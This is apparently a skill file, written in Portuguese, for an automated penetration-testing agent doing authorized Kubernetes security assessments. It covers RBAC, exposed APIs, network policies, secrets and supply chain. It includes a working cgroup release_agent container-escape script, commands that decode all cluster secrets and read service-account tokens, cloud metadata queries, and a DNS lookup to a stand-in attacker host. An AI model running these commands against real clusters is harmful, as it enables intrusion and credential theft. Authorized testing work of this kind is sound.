---
name: kubernetes
description: Teste de segurança em cluster Kubernetes - RBAC, exposição de API, escapes de container, network policies, segredos e supply chain
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
  origin: strix-agents/cloud/kubernetes.md
---

# Teste de Segurança em Kubernetes

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Teste de segurança em cluster Kubernetes - RBAC, exposição de API, escapes de container, network policies, segredos e supply chain

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox Kali ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Clusters Kubernetes expõem uma superfície de ataque grande pelo API server, kubelet, etcd e configurações de workload. Más configurações em RBAC, network policies e security contexts de container são comuns e levam com frequência a escalação de privilégio, movimento lateral e tomada do cluster. Esta skill cobre cenários de acesso direto ao cluster. Para acesso a Kubernetes mediado por SSRF, veja a skill ssrf.

### Superfície de Ataque

**Escopo**
- API server do Kubernetes (tipicamente porta 6443 ou 443)
- API do kubelet (porta 10250 autenticada, porta 10255 read-only depreciada)
- etcd (portas 2379/2380, guarda todo o estado do cluster, incluindo segredos)
- Endpoints de metadata do provedor de nuvem alcançáveis a partir dos pods
- Container runtimes (containerd, CRI-O) via acesso ao socket
- Sidecars de service mesh e ingress controllers

**Pontos de entrada**
- API server exposto com autenticação fraca ou anônima
- Pod comprometido com token de service account montado
- Runner de CI/CD com credenciais de cluster (arquivos kubeconfig, tokens IRSA)
- UIs de gestão expostas (Kubernetes Dashboard, Rancher, ArgoCD)
- Acesso no nível do node via SSH, metadata de instância de nuvem ou escape de container

**Métodos de autenticação**
- Tokens de service account (montados em `/var/run/secrets/kubernetes.io/serviceaccount/token`)
- Certificados de cliente (arquivos kubeconfig, comuns em configs de CI/CD, home dirs, storage de nuvem)
- Tokens OIDC, tokens de webhook, mapeamentos IAM-para-K8s do provedor de nuvem (EKS IRSA, GKE Workload Identity)
- Acesso anônimo (habilitado por default; requisições não autenticadas viram `system:anonymous` / `system:unauthenticated`, com apenas as permissões RBAC explicitamente vinculadas, como roles públicas de discovery/info)

### Vulnerabilidades principais

#### Más configurações de RBAC

- Verbs ou resources curinga em bindings de ClusterRole/Role: `verbs: ["*"]`, `resources: ["*"]`
- `cluster-admin` vinculado a service accounts que não precisam disso
- Pods rodando com `automountServiceAccountToken: true` (o default) quando não há necessidade de acesso à API
- Grupo `system:anonymous` ou `system:unauthenticated` vinculado a roles permissivas
- Roles que concedem os verbs `escalate`, `bind` ou `impersonate`

**Teste:**
```
kubectl auth can-i --list
kubectl auth can-i create pods --as=system:serviceaccount:default:default
kubectl get clusterrolebindings -o json | jq '.items[] | select(.subjects[]?.name == "system:anonymous")'
```

#### APIs expostas

- API server com `--anonymous-auth=true` e RBAC permissivo para usuários anônimos
- Porta read-only 10255 do kubelet servindo `/pods`, `/spec`, `/stats`
- etcd sem autenticação por certificado de cliente: `etcdctl get / --prefix --keys-only`
- Kubernetes Dashboard com skip-login ou token default
- Endpoints de métricas (`/metrics`, `/debug/pprof`) vazando estado interno

**Teste:**
```
curl -sk https://<api-server>:6443/api/v1/namespaces
curl -s http://<node-ip>:10255/pods
curl -s http://<node-ip>:10255/metrics
```

#### Escapes de container

- `privileged: true` no securityContext concede todas as capabilities Linux e acesso a devices
- `hostPID: true` habilita acesso a `/proc` dos processos do host e `nsenter` para o namespace do host
- `hostNetwork: true` coloca o pod na stack de rede do host
- Socket de Docker/containerd montado (`/var/run/docker.sock`, `/run/containerd/containerd.sock`)
- `CAP_SYS_ADMIN` + AppArmor unconfined habilita escape de mount namespace via cgroup release_agent
- Mounts `hostPath` graváveis para `/`, `/etc` ou `/var/run`

**Teste:**
```
# Verifica se roda privilegiado
cat /proc/1/status | grep -i cap
# Lista processos do host via hostPID
ls /proc/*/cmdline 2>/dev/null | head -20
# Verifica sockets montados
ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
# Escape por cgroup v1 release_agent (privileged + CAP_SYS_ADMIN)
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/exploit.sh" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /exploit.sh && echo "ps aux > $host_path/out" >> /exploit.sh && chmod +x /exploit.sh
sh -c 'echo $$ > /tmp/cgrp/x/cgroup.procs'
```

#### Lacunas de network policy

- Sem objetos NetworkPolicy, todo tráfego pod-a-pod é permitido por default
- Policies de egress ausentes, permitindo que pods alcancem metadata da nuvem, C2 externo ou serviços internos
- Policies que selecionam por label de namespace mas não consideram label-squatting
- DNS (porta 53 UDP/TCP) frequentemente isento das regras de egress, habilitando DNS tunneling

**Teste:**
```
kubectl get networkpolicies --all-namespaces
# De dentro de um pod, testa alcance lateral
curl -s http://<other-pod-ip>:<port>/
curl -s http://169.254.169.254/latest/meta-data/
nslookup attacker.com
```

#### Problemas de gestão de segredos

- Segredos guardados em base64 no etcd (não criptografados em repouso por default)
- Segredos injetados por variáveis de ambiente (visíveis em `/proc/*/environ`, `docker inspect`, crash dumps)
- ConfigMaps contendo credenciais, API keys, connection strings
- Tokens de service account automontados em pods que nunca chamam a API
- Segredos de release do Helm contendo os values completos do chart com credenciais

**Teste:**
```
kubectl get secrets --all-namespaces -o json | jq '.items[].metadata.name'
kubectl get secret <name> -o json | jq '.data | map_values(@base64d)'
env | grep -iE 'password|key|token|secret|credential'
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

#### Más configurações de workload

- Containers rodando como root (`runAsUser: 0` ou sem securityContext definido)
- Ausência de `readOnlyRootFilesystem: true`
- Sem resource limits (habilita ataques de exaustão de recurso, DoS noisy neighbor)
- `allowPrivilegeEscalation: true` (o default)
- Ausência de `seccompProfile` ou anotações AppArmor

**Teste:**
```
kubectl get pods -o json | jq '.items[].spec.containers[].securityContext'
kubectl get pods -o json | jq '.items[] | select(.spec.containers[].securityContext.privileged == true) | .metadata.name'
```

#### Riscos de supply chain

- Imagens puxadas de registries públicos sem pin por digest (a tag `:latest` é mutável)
- Sem assinatura de imagem ou admission policy (Kyverno, OPA Gatekeeper, Sigstore)
- Init containers ou injetores de sidecar puxando imagens não confiáveis
- Charts Helm de repositórios não verificados com hooks de post-install
- Pipelines de CI/CD com acesso amplo ao cluster e sem scanning de imagem

**Teste:**
```
kubectl get pods -o json | jq '.items[].spec.containers[].image' | grep -v '@sha256'
kubectl get pods -o json | jq '.items[].spec.containers[].image' | grep ':latest'
```

### Técnicas de bypass

**Reuso de token**
- Tokens de service account de um pod alcançam qualquer objeto de API para o qual a SA tenha permissão
- Tokens de sistemas de CI/CD costumam ter acesso amplo (deploy, create, delete)
- Tokens expirados ainda podem funcionar se a verificação de token estiver mal configurada

**Manipulação de label**
- Se RBAC ou NetworkPolicy seleciona por label e o atacante consegue definir labels no próprio pod, ele fura as restrições
- Labels de namespace usados para admission control podem ser manipulados se o atacante tiver `update` em namespaces

**Bypass de admission webhook**
- Requisições dry-run furam webhooks mutating
- Alguns webhooks só checam grupos de API específicos, deixando outros sem proteção
- Falhas de webhook configuradas como `failurePolicy: Ignore` furam a validação silenciosamente

**Acesso direto ao kubelet**
- A API do kubelet na porta 10250 aceita comandos independentemente do API server
- Se você alcança o kubelet de um node, faz exec em qualquer pod daquele node
- Acesso anônimo ao kubelet: `curl -sk https://<node>:10250/runningpods/`

### Metodologia de teste

1. **Enumerar acesso** - Determinar o contexto de auth atual: `kubectl auth whoami`, `kubectl auth can-i --list`
2. **Mapear o cluster** - Listar namespaces, pods, services, nodes e seus labels: `kubectl get all -A`
3. **Checar RBAC** - Revisar ClusterRoleBindings e RoleBindings em busca de concessões permissivas demais
4. **Sondar APIs** - Testar alcançabilidade do API server, kubelet, etcd e dashboard a partir do seu contexto
5. **Inspecionar workloads** - Checar securityContext, hostPID/hostNetwork, mounts de volume e tags de imagem
6. **Testar alcance de rede** - De um pod comprometido, sondar outros pods, services, endpoints de metadata e hosts externos
7. **Extrair segredos** - Enumerar secrets, env vars, tokens montados e values de release do Helm
8. **Escalar** - Encadear achados: token de SA + RBAC permissivo -> criar pod privilegiado -> acesso ao node -> cluster-admin
9. **Benchmark** - Rodar `kube-bench` para conformidade CIS, `kubesec` para score de hardening de workload, `trivy` para CVEs de imagem

### Validação

1. Provar acesso a recursos além do escopo previsto (leitura de segredo cross-namespace, exec em pod de outro time)
2. Demonstrar o caminho de escalação de privilégio do acesso inicial até permissões elevadas (token de SA -> cluster-admin)
3. Mostrar a extração real de credencial (token, kubeconfig) e verificar que ela concede o nível de acesso alegado
4. Para escapes de container, demonstrar leitura do filesystem do host ou visibilidade de processo do host sem ações destrutivas
5. Confirmar lacunas de NetworkPolicy mostrando conexões bem-sucedidas cross-namespace ou para endpoint de metadata

### Falsos positivos

- `kubectl auth can-i` devolvendo `yes` para service accounts restringidas por admission controllers ou policies OPA
- Porta 10250 do kubelet alcançável mas devolvendo 401/403 (a autenticação está funcionando corretamente)
- NetworkPolicy ausente em um namespace que usa CNI com default-deny (Calico GlobalNetworkPolicy)
- Tokens de service account montados mas não usados, com admission controllers impedindo o abuso
- Imagens usando a tag `:latest` mas puxadas de registry privado com tags imutáveis habilitadas

### Impacto

- Comprometimento total do cluster a partir de um único binding RBAC ou service account mal configurado
- Movimento lateral entre namespaces e workloads via comunicação pod-a-pod
- Comprometimento da conta de nuvem via acesso ao endpoint de metadata a partir dos pods (chaves AWS, tokens GCP, MSI Azure)
- Ataques de supply chain via imagens base comprometidas ou hooks de chart Helm
- Exfiltração de dados de secrets, ConfigMaps e volumes persistentes
- Negação de serviço por exaustão de recurso em clusters sem resource quotas

### Dicas práticas

1. Comece com `kubectl auth can-i --list` para entender seu raio de explosão antes de sondar qualquer coisa
2. Tokens de service account em `/var/run/secrets/` são seu primeiro ponto de pivô a partir de qualquer pod comprometido
3. Teste o acesso ao endpoint de metadata cedo - credenciais de nuvem vindas de pods são o caminho mais rápido para cluster-admin
4. Verifique acesso ao namespace `kube-system` - os controllers ali costumam ter permissões equivalentes a cluster-admin
5. A saída do `kube-bench` é barulhenta, mas destaca as falhas de benchmark CIS que mais importam
6. Escapes de container via cgroup release_agent exigem `CAP_SYS_ADMIN` (via `privileged: true` ou concessão explícita de capability) mais confinamento AppArmor/seccomp permissivo
7. Segredos de release do Helm (`sh.helm.release.v1.*`) no `kube-system` costumam conter credenciais dos values do chart
8. DNS de dentro de um pod revela nomes de serviço: `dig +short SRV *.*.svc.cluster.local`
9. Ao testar RBAC, use impersonation com `--as=` para checar o que outras service accounts conseguem fazer

### Resumo

Falhas de segurança em Kubernetes normalmente se encadeiam: um único binding de role mal configurado ou uma network policy ausente habilita movimento lateral, que leva à extração de segredos, que leva ao acesso a credenciais de nuvem. Teste a cadeia, não só achados isolados. Comece do contexto de auth que você tem, enumere o que ele alcança e escale metodicamente.

## Evidência a capturar
- Requisição e resposta HTTP verbatim (par request/response do proxy),
- PoC mínimo executável e os passos exatos de reprodução,
- Resultado observado que prova o impacto (dado vazado, execução, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificação OWASP e evidência vinculada.
